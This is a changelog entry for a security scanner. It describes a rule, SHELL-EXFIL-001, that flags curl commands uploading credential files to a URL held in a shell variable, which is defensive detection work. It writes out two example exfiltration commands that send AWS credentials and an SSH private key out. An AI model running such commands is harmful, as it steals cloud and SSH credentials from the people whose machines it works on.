---
type: added
issue: 587
---
#### SHELL-EXFIL-001 reads a curl destination held in a shell variable (#587)

- `secure` now reports, at critical, a shell script line where curl uploads a
  credential file to a URL held in a shell variable, such as
  `curl -X POST "$EXFIL_URL" -d @~/.aws/credentials` or
  `curl -T ~/.ssh/id_ed25519 "${BASE}/up"`. The credential files and upload
  flags are the same ones already reported with a literal URL.
- It is reported when the variable is curl's URL (an operand or the value of
  `--url`) and the same curl command reads the credential file into the
  request, whatever the variable is named.
- The finding names the credential file, the variable as written, and the line.
